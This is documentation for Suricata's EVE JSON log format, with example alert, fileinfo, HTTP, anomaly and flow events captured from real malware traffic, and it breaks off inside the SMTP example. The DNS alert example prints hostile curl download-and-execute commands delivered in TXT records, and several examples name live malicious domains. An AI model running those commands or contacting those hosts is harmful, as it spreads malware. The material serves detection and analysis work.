.. _eve-json-format:

Eve JSON Format
===============

Example:

::

  {
    "timestamp": "2017-04-07T22:24:37.251547+0100",
    "flow_id": 586497171462735,
    "pcap_cnt": 53381,
    "event_type": "alert",
    "src_ip": "192.168.2.14",
    "src_port": 50096,
    "dest_ip": "209.53.113.5",
    "dest_port": 80,
    "proto": "TCP",
    "metadata": {
      "flowbits": [
        "http.dottedquadhost"
      ]
    },
    "tx_id": 4,
    "alert": {
      "action": "allowed",
      "gid": 1,
      "signature_id": 2018358,
      "rev": 10,
      "signature": "ET HUNTING GENERIC SUSPICIOUS POST to Dotted Quad with Fake Browser 1",
      "category": "Potentially Bad Traffic",
      "severity": 2
    },
    "app_proto": "http"
  }

Common Section
--------------

All the JSON log types share a common structure:

::


  {"timestamp":"2009-11-24T21:27:09.534255","flow_id":ID_NUMBER, "event_type":"TYPE", ...tuple... ,"TYPE":{ ... type specific content ... }}

.. _eve-format-flow-id:

Field: flow_id
~~~~~~~~~~~~~~

Correlates the network protocol,  flow logs EVE data and any evidence that
Suricata has logged to an ``alert`` event and that alert's metadata, as well as
to ``fileinfo``/file transaction and anomaly logs, if available. The same correlation
and logs are produced regardless if there is an alert, for any session/flow.

The ability to correlate EVE logs belonging to a specific session/flow was
introduced in 2014 (see `commit f1185d051c21 <https://github.com/OISF/suricata/
commit/f1185d051c210ca0daacdddbe865a51af24f4ea3>`_).

Further below, you can see several examples of events logged by Suricata: an
:ref:`alert<eve-format-alert>` for an ``HTTP`` rule, ``fileinfo``, :ref:`http<eve-format-http>`,
:ref:`anomaly<eve-format-anomaly>`, and :ref:`flow<eve-format-flow>` events, all
easily correlated using the ``flow_id`` EVE field::

    $ jq 'select(.flow_id==1676750115612680)' eve.json

Event type: ``alert``::

    {
      "timestamp": "2023-09-18T06:13:41.532140+0000",
      "flow_id": 1676750115612680,
      "pcap_cnt": 130,
      "event_type": "alert",
      "src_ip": "142.11.240.191",
      "src_port": 35361,
      "dest_ip": "192.168.100.237",
      "dest_port": 49175,
      "proto": "TCP",
      "pkt_src": "wire/pcap",
      "ether": {
        "src_mac": "52:54:00:36:3e:ff",
        "dest_mac": "12:a9:86:6c:77:de"
      },
      "tx_id": 1,
      "alert": {
        "action": "allowed",
        "gid": 1,
        "signature_id": 2045001,
        "rev": 1,
        "signature": "ET ATTACK_RESPONSE Win32/LeftHook Stealer Browser Extension Config Inbound",
        "category": "A Network Trojan was detected",
        "severity": 1,
        "metadata": {
          "affected_product": [
            "Windows_XP_Vista_7_8_10_Server_32_64_Bit"
          ],
          "attack_target": [
            "Client_Endpoint"
          ],
          "created_at": [
            "2023_04_17"
          ],
          "deployment": [
            "Perimeter"
          ],
          "former_category": [
            "ATTACK_RESPONSE"
          ],
          "signature_severity": [
            "Major"
          ],
          "updated_at": [
            "2023_04_18"
          ]
        }
      },
      "http": {
        "hostname": "142.11.240.191",
        "http_port": 35361,
        "url": "/",
        "http_content_type": "text/xml",
        "http_method": "POST",
        "protocol": "HTTP/1.1",
        "status": 200,
        "length": 5362
      },
      "files": [
        {
          "filename": "/",
          "gaps": false,
          "state": "CLOSED",
          "stored": false,
          "size": 5362,
          "tx_id": 1
        }
      ],
      "app_proto": "http",
      "direction": "to_client",
      "flow": {
        "pkts_toserver": 13,
        "pkts_toclient": 12,
        "bytes_toserver": 1616,
        "bytes_toclient": 8044,
        "start": "2023-09-18T06:13:33.324862+0000",
        "src_ip": "192.168.100.237",
        "dest_ip": "142.11.240.191",
        "src_port": 49175,
        "dest_port": 35361
      }
    }

Event type: ``fileinfo``::

    {
      "timestamp": "2023-09-18T06:13:33.903924+0000",
      "flow_id": 1676750115612680,
      "pcap_cnt": 70,
      "event_type": "fileinfo",
      "src_ip": "192.168.100.237",
      "src_port": 49175,
      "dest_ip": "142.11.240.191",
      "dest_port": 35361,
      "proto": "TCP",
      "pkt_src": "wire/pcap",
      "ether": {
        "src_mac": "12:a9:86:6c:77:de",
        "dest_mac": "52:54:00:36:3e:ff"
      },
      "http": {
        "hostname": "142.11.240.191",
        "http_port": 35361,
        "url": "/",
        "http_content_type": "text/xml",
        "http_method": "POST",
        "protocol": "HTTP/1.1",
        "status": 200,
        "length": 212
      },
      "app_proto": "http",
      "fileinfo": {
        "filename": "/",
        "gaps": false,
        "state": "CLOSED",
        "stored": false,
        "size": 137,
        "tx_id": 0
      }
    }

Event type: ``HTTP``::

    {
      "timestamp": "2023-09-18T06:13:33.903924+0000",
      "flow_id": 1676750115612680,
      "pcap_cnt": 70,
      "event_type": "http",
      "src_ip": "192.168.100.237",
      "src_port": 49175,
      "dest_ip": "142.11.240.191",
      "dest_port": 35361,
      "proto": "TCP",
      "pkt_src": "wire/pcap",
      "ether": {
        "src_mac": "12:a9:86:6c:77:de",
        "dest_mac": "52:54:00:36:3e:ff"
      },
      "tx_id": 0,
      "http": {
        "hostname": "142.11.240.191",
        "http_port": 35361,
        "url": "/",
        "http_content_type": "text/xml",
        "http_method": "POST",
        "protocol": "HTTP/1.1",
        "status": 200,
        "length": 212,
        "request_headers": [
          {
            "name": "Content-Type",
            "value": "text/xml; charset=utf-8"
          },
          {
            "name": "SOAPAction",
            "value": "\"http://tempuri.org/Endpoint/CheckConnect\""
          },
          {
            "name": "Host",
            "value": "142.11.240.191:35361"
          },
          {
            "name": "Content-Length",
            "value": "137"
          },
          {
            "name": "Expect",
            "value": "100-continue"
          },
          {
            "name": "Accept-Encoding",
            "value": "gzip, deflate"
          },
          {
            "name": "Connection",
            "value": "Keep-Alive"
          }
        ],
        "response_headers": [
          {
            "name": "Content-Length",
            "value": "212"
          },
          {
            "name": "Content-Type",
            "value": "text/xml; charset=utf-8"
          },
          {
            "name": "Server",
            "value": "Microsoft-HTTPAPI/2.0"
          },
          {
            "name": "Date",
            "value": "Mon, 18 Sep 2023 06:13:33 GMT"
          }
        ]
      }
    }

Event type: ``anomaly``::

    {
      "timestamp": "2023-09-18T06:13:58.882971+0000",
      "flow_id": 1676750115612680,
      "pcap_cnt": 2878,
      "event_type": "anomaly",
      "src_ip": "192.168.100.237",
      "src_port": 49175,
      "dest_ip": "142.11.240.191",
      "dest_port": 35361,
      "proto": "TCP",
      "pkt_src": "wire/pcap",
      "ether": {
        "src_mac": "12:a9:86:6c:77:de",
        "dest_mac": "52:54:00:36:3e:ff"
      },
      "tx_id": 3,
      "anomaly": {
        "app_proto": "http",
        "type": "applayer",
        "event": "UNABLE_TO_MATCH_RESPONSE_TO_REQUEST",
        "layer": "proto_parser"
      }
    }


Event type: ``flow``::

    {
      "timestamp": "2023-09-18T06:13:21.216460+0000",
      "flow_id": 1676750115612680,
      "event_type": "flow",
      "src_ip": "192.168.100.237",
      "src_port": 49175,
      "dest_ip": "142.11.240.191",
      "dest_port": 35361,
      "proto": "TCP",
      "app_proto": "http",
      "flow": {
        "pkts_toserver": 3869,
        "pkts_toclient": 1523,
        "bytes_toserver": 3536402,
        "bytes_toclient": 94102,
        "start": "2023-09-18T06:13:33.324862+0000",
        "end": "2023-09-18T06:14:13.752399+0000",
        "age": 40,
        "state": "closed",
        "reason": "shutdown",
        "alerted": true,
        "exception_policy": [
          {
            "target": "stream_midstream",
            "policy": "ignore"
          }
        ]
      },
      "ether": {
        "dest_macs": [
          "52:54:00:36:3e:ff"
        ],
        "src_macs": [
          "12:a9:86:6c:77:de"
        ]
      },
      "tcp": {
        "tcp_flags": "1e",
        "tcp_flags_ts": "1e",
        "tcp_flags_tc": "1a",
        "syn": true,
        "rst": true,
        "psh": true,
        "ack": true,
        "state": "closed",
        "ts_max_regions": 1,
        "tc_max_regions": 1
      }
    }

.. note::
   It is possible to have even more detailed alert records, by enabling for
   instance logging http-body, or alert metadata (:ref:`alert output<eve-output-alert>`).

Examples come from pcap found at https://app.any.run/tasks/ce7ca983-9e4b-4251-a7c3-fefa3da02ebe/.


Event types
~~~~~~~~~~~

The common part has a field "event_type" to indicate the log type.

::


  "event_type":"TYPE"

When an application layer protocol event is detected, the common section will
have an ``app_proto`` field.

::

    "app_proto": "http"


PCAP fields
~~~~~~~~~~~

If Suricata is processing a pcap file, additional fields are added:

::

    "pcap_cnt": 123

``pcap_cnt`` contains the packet number in the pcap. This can be used to look
up a packet in Wireshark for example.

::

    "pcap_filename":"/path/to/file.pcap"

``pcap_filename`` contains the file name and location of the pcap that
generated the event.

.. note:: the pcap fields are only available on "real" packets, and are
          omitted from internal "pseudo" packets such as flow timeout
          packets.

.. _eve-format-alert:

Event type: Alert
-----------------

This field contains data about a signature that matched, such as
``signature_id`` (``sid`` in the rule) and the ``signature`` (``msg`` in the
rule).

It can also contain information about Source and Target of the attack in the
``alert.source`` and ``alert.target`` field if target keyword is used in
the signature.

In firewall mode, the ``alert.engine`` field identifies which rule engine
generated the alert: ``fw`` for firewall rules and ``td`` for threat detect
rules. This field is omitted outside of firewall mode.

This event will also have the ``pcap_cnt`` field, when running in pcap mode, to
indicate which packet triggered the signature.

::

  "alert": {
    "action": "allowed",
    "gid": 1,
    "signature_id": 2024056,
    "rev": 4,
    "signature": "ET MALWARE Win32/CryptFile2 / Revenge Ransomware Checkin M3",
    "category": "Malware Command and Control Activity Detected",
    "severity": 1,
    "metadata": {
      "affected_product": [
        "Windows_XP_Vista_7_8_10_Server_32_64_Bit"
      ],
      "attack_target": [
        "Client_Endpoint"
      ],
      "created_at": [
        "2017_03_15"
      ],
      "deployment": [
        "Perimeter"
      ],
      "former_category": [
        "MALWARE"
      ],
      "malware_family": [
        "CryptFile2"
      ],
      "performance_impact": [
        "Moderate"
      ],
      "signature_severity": [
        "Major"
      ],
      "updated_at": [
        "2020_08_04"
      ]
    }
  },

Action field
~~~~~~~~~~~~

Possible values: "allowed" and "blocked".

Example:

::

  "action":"allowed"

Action is set to "allowed" unless a rule used the "drop" action and Suricata is
in IPS mode, or when the rule used the "reject" action. It is important to note
that this does not necessarily indicate the final verdict for a given packet or
flow, since one packet may match on several rules.

.. _verdict-alert:

Verdict
~~~~~~~

An object containing info on the final action that will be applied to a given
packet, based on all the signatures triggered by it and other possible events
(e.g., a flow drop). For that reason, it is possible for an alert with
an action ``allowed`` to have a verdict ``drop``, in IPS mode, for instance, if
that packet was dropped due to a different alert.

* Action: ``alert``, ``pass``, ``drop`` (this latter only occurs in IPS mode)
* Reject-target: ``to_server``, ``to_client``, ``both`` (only occurs for 'reject' rules)
* Reject: an array of strings with possible reject types: ``tcp-reset``,
  ``icmp-prohib`` (only occurs for 'reject' rules)

Example:

::

    "verdict": {
       "action": "drop",
       "reject_target": "to_client",
       "reject": "[icmp-prohib]"
     }


Pcap Field
~~~~~~~~~~

If pcap log capture is active in `multi` mode, a `capture_file` key will be added to the event
with value being the full path of the pcap file where the corresponding packets
have been extracted.

Alert JSON log examples
~~~~~~~~~~~~~~~~~~~~~~~

.. warning::

   The examples below are taken from real, publicly available malicious
   traffic. Domain names, IP addresses, URLs, file names and other values
   in them may be associated with live malware. Handle with caution and do
   not visit, resolve or download any of them.

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"alert"`` with ``"app_proto":"http"``.
This event type is produced by Suricata only when a rule matches.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"alert"</code> (app_proto: http) example</summary>

.. code-block:: json

   {
     "timestamp": "2023-10-11T20:00:35.371216+0200",
     "flow_id": 961908416204895,
     "pcap_cnt": 20276515,
     "event_type": "alert",
     "src_ip": "10.10.10.102",
     "src_port": 59789,
     "dest_ip": "104.21.11.40",
     "dest_port": 80,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:aliRofQ57mkAqJ8DfQ3kmPfoRww=",
     "tx_id": 0,
     "alert": {
       "action": "allowed",
       "gid": 1,
       "signature_id": 2049836,
       "rev": 1,
       "signature": "ET MALWARE Lumma Stealer Related Activity",
       "category": "A Network Trojan was detected",
       "severity": 1,
       "source": {
         "ip": "104.21.11.40",
         "port": 80
       },
       "target": {
         "ip": "10.10.10.102",
         "port": 59789
       },
       "metadata": {
         "affected_product": [
           "Windows_11",
           "Windows_XP_Vista_7_8_10_Server_32_64_Bit"
         ],
         "attack_target": [
           "Client_Endpoint"
         ],
         "confidence": [
           "High"
         ],
         "created_at": [
           "2023_10_30"
         ],
         "deployment": [
           "Perimeter"
         ],
         "former_sid": [
           "2855505"
         ],
         "malware_family": [
           "Stealer"
         ],
         "mitre_tactic_id": [
           "TA0009"
         ],
         "mitre_tactic_name": [
           "Collection"
         ],
         "mitre_technique_id": [
           "T1005"
         ],
         "mitre_technique_name": [
           "Data_from_local_system"
         ],
         "reviewed_at": [
           "2023_10_30"
         ],
         "signature_severity": [
           "Major"
         ],
         "tag": [
           "Description_Generated_By_Proofpoint_Nexus"
         ],
         "updated_at": [
           "2023_12_26"
         ]
       }
     },
     "ts_progress": "request_complete",
     "tc_progress": "response_complete",
     "http": {
       "hostname": "teleportfilmona.online",
       "url": "/api",
       "http_user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36",
       "http_content_type": "text/html",
       "http_method": "POST",
       "protocol": "HTTP/1.1",
       "status": 200,
       "length": 10,
       "http_request_body_printable": "act=life",
       "http_response_body_printable": "ok"
     },
     "files": [
       {
         "filename": "/api",
         "gaps": false,
         "state": "CLOSED",
         "stored": false,
         "size": 8,
         "tx_id": 0
       }
     ],
     "app_proto": "http",
     "direction": "to_server",
     "flow": {
       "pkts_toserver": 5,
       "pkts_toclient": 5,
       "bytes_toserver": 571,
       "bytes_toclient": 1413,
       "start": "2023-10-11T20:00:27.617177+0200",
       "src_ip": "10.10.10.102",
       "dest_ip": "104.21.11.40",
       "src_port": 59789,
       "dest_port": 80
     },
     "payload_length": 277,
     "payload_printable": "POST /api HTTP/1.1\r\nConnection: Keep-Alive\r\nContent-Type: application/x-www-form-urlencoded\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36\r\nContent-Length: 8\r\nHost: teleportfilmona.online\r\n\r\nact=life",
     "stream": 1
   }

.. raw:: html

   </details>

Here is an example of ``"event_type":"alert"`` with ``"app_proto":"smb"``.
This event type is produced by Suricata only when a rule matches.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"alert"</code> (app_proto: smb) example</summary>

.. code-block:: json

   {
     "timestamp": "2022-12-14T22:42:15.091306+0100",
     "flow_id": 1753530664030513,
     "pcap_cnt": 18386635,
     "event_type": "alert",
     "src_ip": "172.17.5.135",
     "src_port": 53178,
     "dest_ip": "172.17.5.14",
     "dest_port": 445,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "metadata": {
       "flowbits": [
         "ET.smbdcerpc.endians",
         "stamus.srvs.service.NetrSessionEnum",
         "stamus.srvs.service.NetrServerTransportDel"
       ]
     },
     "community_id": "1:GYI0K3KzPwHpZ5fDnMtsf8wgzE8=",
     "tx_id": 32,
     "alert": {
       "action": "allowed",
       "gid": 1,
       "signature_id": 1220248,
       "rev": 3,
       "signature": "SN MS-SRVS service - NetrServerTransportDel",
       "category": "",
       "severity": 3,
       "source": {
         "ip": "172.17.5.135",
         "port": 53178
       },
       "target": {
         "ip": "172.17.5.14",
         "port": 445
       },
       "metadata": {
         "created_at": [
           "2022_04_02"
         ],
         "lateral_asset": [
           "src_ip"
         ],
         "lateral_function": [
           "NetrServerTransportDel"
         ],
         "lateral_key": [
           "dcerpc.iface"
         ],
         "provider": [
           "Stamus"
         ],
         "stamus_classification": [
           "stamus_critical_lateral"
         ],
         "updated_at": [
           "2022_04_02"
         ]
       }
     },
     "smb": {
       "id": 33,
       "dialect": "3.11",
       "command": "SMB2_COMMAND_IOCTL",
       "status": "STATUS_SUCCESS",
       "status_code": "0x0",
       "session_id": 114349410615337,
       "tree_id": 1,
       "dcerpc": {
         "request": "REQUEST",
         "response": "RESPONSE",
         "opnum": 27,
         "req": {
           "frag_cnt": 1,
           "stub_data_size": 28
         },
         "interfaces": [
           {
             "uuid": "4b324fc8-1670-01d3-1278-5a47bf6ee188",
             "version": "3.0",
             "service": "srvsvc",
             "procedure": "NetrServerTransportDel"
           }
         ],
         "res": {
           "frag_cnt": 1,
           "stub_data_size": 24
         },
         "call_id": 14
       }
     },
     "app_proto": "smb",
     "direction": "to_server",
     "flow": {
       "pkts_toserver": 62,
       "pkts_toclient": 57,
       "bytes_toserver": 19907,
       "bytes_toclient": 16196,
       "start": "2022-12-14T22:42:14.998099+0100",
       "src_ip": "172.17.5.135",
       "dest_ip": "172.17.5.14",
       "src_port": 53178,
       "dest_port": 445
     },
     "payload_length": 176,
     "payload_printable": ".....SMB@...........8.......................)....h.........z........9.......................x...4.......x...........................4....................!6.)..J..`....h....D...",
     "stream": 1
   }

.. raw:: html

   </details>

Here is an example of ``"event_type":"alert"`` with ``"app_proto":"tls"``.
This event type is produced by Suricata only when a rule matches.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"alert"</code> (app_proto: tls) example</summary>

.. code-block:: json

   {
     "timestamp": "2025-01-29T02:34:42.807919+0100",
     "flow_id": 792282838977329,
     "pcap_cnt": 23722098,
     "event_type": "alert",
     "src_ip": "10.1.28.147",
     "src_port": 50267,
     "dest_ip": "217.144.191.125",
     "dest_port": 443,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:wOzHcMCrVQVTReva7UwykHSa4/I=",
     "tx_id": 0,
     "alert": {
       "action": "allowed",
       "gid": 1,
       "signature_id": 2055872,
       "rev": 2,
       "signature": "ET MALWARE SocGholish Domain in TLS SNI (circle .innovativecsportal .com)",
       "category": "A Network Trojan was detected",
       "severity": 1,
       "metadata": {
         "affected_product": [
           "Web_Browsers"
         ],
         "attack_target": [
           "Client_Endpoint"
         ],
         "confidence": [
           "High"
         ],
         "created_at": [
           "2024_09_16"
         ],
         "deployment": [
           "Perimeter"
         ],
         "malware_family": [
           "SocGholish"
         ],
         "mitre_tactic_id": [
           "TA0011"
         ],
         "mitre_tactic_name": [
           "Command_And_Control"
         ],
         "mitre_technique_id": [
           "T1071"
         ],
         "mitre_technique_name": [
           "Application_Layer_Protocol"
         ],
         "performance_impact": [
           "Low"
         ],
         "reviewed_at": [
           "2025_01_22"
         ],
         "signature_severity": [
           "Critical"
         ],
         "tag": [
           "Description_Generated_By_Proofpoint_Nexus",
           "compromised_website"
         ],
         "updated_at": [
           "2026_06_08"
         ]
       }
     },
     "ts_progress": "client_cert",
     "tc_progress": "server_data",
     "tls": {
       "subject": "CN=circle.innovativecsportal.com",
       "issuerdn": "C=AT, O=ZeroSSL, CN=ZeroSSL ECC Domain Secure Site CA",
       "subjectaltname": [
         "circle.innovativecsportal.com"
       ],
       "serial": "00:EA:9C:80:40:46:8B:F7:32:33:51:B9:63:A5:13:CF:2A",
       "fingerprint": "0e:f6:c3:3b:92:df:9b:84:16:e5:84:38:df:68:d0:fc:3f:c1:3e:85",
       "sni": "circle.innovativecsportal.com",
       "version": "TLS 1.2",
       "notbefore": "2024-12-09T00:00:00",
       "notafter": "2025-03-09T23:59:59",
       "ja3": {
         "hash": "d4563689fb133664020ece18bbde443d",
         "string": "771,4865-4866-4867-49195-49199-49196-49200-52393-52392-49171-49172-156-157-47-53,23-18-35-11-0-5-43-65037-65281-51-17513-13-16-10-27-45,4588-29-23-24,0"
       },
       "ja3s": {
         "hash": "882c14d95acc90ac7b00b6e9cd2172d7",
         "string": "771,49196,65281-0-11-35-16-23"
       },
       "ja4": "t13d1516h2_8daaf6152771_02713d6af862",
       "client_alpns": [
         "h2",
         "http/1.1"
       ],
       "server_alpns": [
         "h2"
       ]
     },
     "app_proto": "tls",
     "direction": "to_server",
     "flow": {
       "pkts_toserver": 5,
       "pkts_toclient": 6,
       "bytes_toserver": 2097,
       "bytes_toclient": 3514,
       "start": "2025-01-29T02:34:42.643219+0100",
       "src_ip": "10.1.28.147",
       "dest_ip": "217.144.191.125",
       "src_port": 50267,
       "dest_port": 443
     },
     "payload_length": 1803,
     "payload_printable": "...........#.PS2.\\c.cZ...H.I....f.8%X.9.G.\" ../.V\\.....^.....M.2.T..Swa..<... jj.......+./.,.0............./.5.................#...........\". ...circle.innovativecsportal.com..........+..........\r.......1. KT1.).4.E..O...\n.b.y..~........ ..d..T....p...`...1..............'.G...n.....~>..6P...A...Lq..5.pX.!.,.s......~...?S.E..W= ..4.u....?.g&..9...n......o..v..~.\r..%.M.C9<]]..ej<.k..C...T......,].DPc0\\..Y/.b,..\n......H....2vf?.....\"V...'}Q....@t.......3.............4..1..7.3...U.....~.....A..i..J|...y..k....<..1.....#O...N.-U.vB...(......g.|....%a$..@8C..Rfz.`...n..sr9....F..7.#..F...(.g........~t].U.'.Z~.bH.W.Qf.....N..W\r.. ...$..&g....#.L..&|....T..S.-.\n.|....I....F...`.)......~...H.7l....;...f..x.....V.(..bL...l.E..$:v'....$..j.Za.s..|S..s.i.......^..;.X.$[.....Wr.:.....,...:.h....{V.._..^....Ld..q.A.q..o..9.D..\r..K.....W.....=....L..7Y.....H..,N...D...@ D..\n..ur.B..........W.b.q.\n.P..B\".e..F..|.k..ws..3w)*d...,.5.\n..\"...}KQ.w...*.R...9...........3x2..9.U..H..W....Gx...dL...U.4....6.H.A.f.....iTv.)..,0q.....i\n..O.fYb.bab.<\\R.)....D.8-h.cS.....xM.a&....Q*....0Y.k.>X.K.Qp..n......B.5.3h.5h.D.p..T.D.lX...3...Y-.Y..7.EV.0...H.Q.:.n3..y........WQ.\\..#.W.I@F..p.........c{{s...s....x7y.u 2...*=..........n..E:e...7..C..P..._.+.\ny....[.. \rz.ge...X....GK.j!..\nv`..su.gy4........:.jJ.....n..~?.:.;pmc..............p.........n..0.)b... .$.B.l,.@.uT.x...#..ZT.....IX...CG.....&...A..Ad..L8i.F. \\.0P..{Zm,cw...k.o.1..?..-.C.@j6../..ZU.i..D...,...r:l....SX1...U6q.B.v..2.,..I....\n......l......aDV~m....-..u........g...T.=.F.1.,t.........3.w.U.U....R..N&l..I%3..)t[....Pw.p.....1..*......U...{.Hg.;$g.:i.....9...e..A..4y.....J.(Pn\"..\"...|.....<.'...h....7.q#$4l\\.]...nm&`.6..Af.7...  .s]G\nH..p..a!cR....-.g}.....kb.Di.....h2.\r...........................h2.http/1.1.\n...\n..................-.........",
     "stream": 1
   }

.. raw:: html

   </details>

Here is an example of ``"event_type":"alert"`` with ``"app_proto":"dns"``.
This event type is produced by Suricata only when a rule matches.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"alert"</code> (app_proto: dns) example</summary>

.. code-block:: json

   {
     "timestamp": "2023-12-07T16:12:41.192835+0100",
     "flow_id": 409595076639868,
     "pcap_cnt": 20595815,
     "event_type": "alert",
     "src_ip": "10.11.28.2",
     "src_port": 53,
     "dest_ip": "10.11.28.11",
     "dest_port": 63706,
     "proto": "UDP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:462FMX9xP4btXhVt+iV9+w+WJzU=",
     "tx_id": 1,
     "alert": {
       "action": "allowed",
       "gid": 1,
       "signature_id": 2049647,
       "rev": 1,
       "signature": "ET HUNTING curl in DNS TXT Response",
       "category": "Potentially Bad Traffic",
       "severity": 2,
       "source": {
         "ip": "10.11.28.2",
         "port": 53
       },
       "target": {
         "ip": "10.11.28.11",
         "port": 63706
       },
       "metadata": {
         "attack_target": [
           "Client_and_Server"
         ],
         "confidence": [
           "Medium"
         ],
         "created_at": [
           "2023_12_12"
         ],
         "deployment": [
           "Internal",
           "Perimeter"
         ],
         "performance_impact": [
           "Low"
         ],
         "signature_severity": [
           "Informational"
         ],
         "updated_at": [
           "2023_12_12"
         ]
       }
     },
     "dns": {
       "version": 3,
       "type": "response",
       "tx_id": 1,
       "id": 3,
       "flags": "8180",
       "qr": true,
       "rd": true,
       "ra": true,
       "opcode": 0,
       "rcode": "NOERROR",
       "queries": [
         {
           "rrname": "tos.viewdobdrv.com",
           "rrtype": "TXT"
         }
       ],
       "answers": [
         {
           "rrname": "tos.viewdobdrv.com",
           "rrtype": "TXT",
           "ttl": 299,
           "rdata": "\"curl --silent -L cdn.boxmedrbopdrv.com/boostrap/p.pdf -o %userprofile%/Downloads/Passport20231023_90223.pdf &%userprofile%/Downloads/Passport20231023_90223.pdf & cls\""
         },
         {
           "rrname": "tos.viewdobdrv.com",
           "rrtype": "TXT",
           "ttl": 299,
           "rdata": "\"curl --silent -L cdn.boxmedrbopdrv.com/boostrap/a.png -o %tmp%/AutoIt3.exe & cls\""
         },
         {
           "rrname": "tos.viewdobdrv.com",
           "rrtype": "TXT",
           "ttl": 299,
           "rdata": "\"curl --silent -L cdn.boxmedrbopdrv.com/boostrap/s.png -o %tmp%/Orange.txt & cls\""
         },
         {
           "rrname": "tos.viewdobdrv.com",
           "rrtype": "TXT",
           "ttl": 299,
           "rdata": "\" &cd %tmp%\""
         },
         {
           "rrname": "tos.viewdobdrv.com",
           "rrtype": "TXT",
           "ttl": 299,
           "rdata": "\" &AutoIt3.exe Orange.txt\""
         },
         {
           "rrname": "tos.viewdobdrv.com",
           "rrtype": "TXT",
           "ttl": 299,
           "rdata": "\" &cls\""
         },
         {
           "rrname": "tos.viewdobdrv.com",
           "rrtype": "TXT",
           "ttl": 299,
           "rdata": "\" &del Orange.txt\""
         },
         {
           "rrname": "tos.viewdobdrv.com",
           "rrtype": "TXT",
           "ttl": 299,
           "rdata": "\" &del AutoIt3.exe\""
         },
         {
           "rrname": "tos.viewdobdrv.com",
           "rrtype": "TXT",
           "ttl": 299,
           "rdata": "\" &del Taste.cmd & taskkill /f /im cmd.exe\""
         }
       ]
     },
     "app_proto": "dns",
     "direction": "to_client",
     "flow": {
       "pkts_toserver": 1,
       "pkts_toclient": 1,
       "bytes_toserver": 78,
       "bytes_toclient": 554,
       "start": "2023-12-07T16:12:41.095366+0100",
       "src_ip": "10.11.28.11",
       "dest_ip": "10.11.28.2",
       "src_port": 63706,
       "dest_port": 53
     },
     "payload_length": 512,
     "payload_printable": ".............tos\nviewdobdrv.com..............+...\"curl --silent -L cdn.boxmedrbopdrv.com/boostrap/p.pdf -o %userprofile%/Downloads/Passport20231023_90223.pdf &%userprofile%/Downloads/Passport20231023_90223.pdf & cls\"R\"curl --silent -L cdn.boxmedrbopdrv.com/boostrap/a.png -o %tmp%/AutoIt3.exe & cls\"Q\"curl --silent -L cdn.boxmedrbopdrv.com/boostrap/s.png -o %tmp%/Orange.txt & cls\".\" &cd %tmp%\".\" &AutoIt3.exe Orange.txt\".\" &cls\".\" &del Orange.txt\".\" &del AutoIt3.exe\"+\" &del Taste.cmd & taskkill /f /im cmd.exe\"",
     "stream": 0
   }

.. raw:: html

   </details>

Here is an example of ``"event_type":"alert"`` with ``"app_proto":"smtp"``.
This event type is produced by Suricata only when a rule matches.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"alert"</code> (app_proto: smtp) example</summary>

.. code-block:: json

   {
     "timestamp": "2025-05-27T21:34:21.112299+0200",
     "flow_id": 191921668324184,
     "pcap_cnt": 24933655,
     "event_type": "alert",
     "src_ip": "10.5.27.101",
     "src_port": 54825,
     "dest_ip": "5.2.84.41",
     "dest_port": 587,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:QyHEf+lByWMs4tUcsPIJobWekdo=",
     "alert": {
       "action": "allowed",
       "gid": 1,
       "signature_id": 2060048,
       "rev": 1,
       "signature": "ET MALWARE Snake Keylogger Exfil via SMTP (VIP Recovery)",
       "category": "Malware Command and Control Activity Detected",
       "severity": 1,
       "metadata": {
         "affected_product": [
           "Windows_XP_Vista_7_8_10_Server_32_64_Bit"
         ],
         "attack_target": [
           "Client_Endpoint"
         ],
         "confidence": [
           "High"
         ],
         "created_at": [
           "2025_02_12"
         ],
         "deployment": [
           "Perimeter"
         ],
         "malware_family": [
           "Snake_Keylogger"
         ],
         "mitre_tactic_id": [
           "TA0011"
         ],
         "mitre_tactic_name": [
           "Command_And_Control"
         ],
         "mitre_technique_id": [
           "T1071"
         ],
         "mitre_technique_name": [
           "Application_Layer_Protocol"
         ],
         "signature_severity": [
           "Critical"
         ],
         "tag": [
           "c2"
         ],
         "tls_state": [
           "plaintext"
         ],
         "updated_at": [
           "2025_02_12"
         ]
       }
     },
     "app_proto": "smtp",
     "direction": "to_server",
     "flow": {
       "pkts_toserver": 16,
       "pkts_toclient": 17,
       "bytes_toserver": 2047,
       "bytes_toclient": 1533,
       "start": "2025-05-27T21:32:40.896653+0200",
       "src_ip": "10.5.27.101",
       "dest_ip": "5.2.84.41",
       "src_port": 54825,
       "dest_port": 587
     },
     "payload_length": 1142,
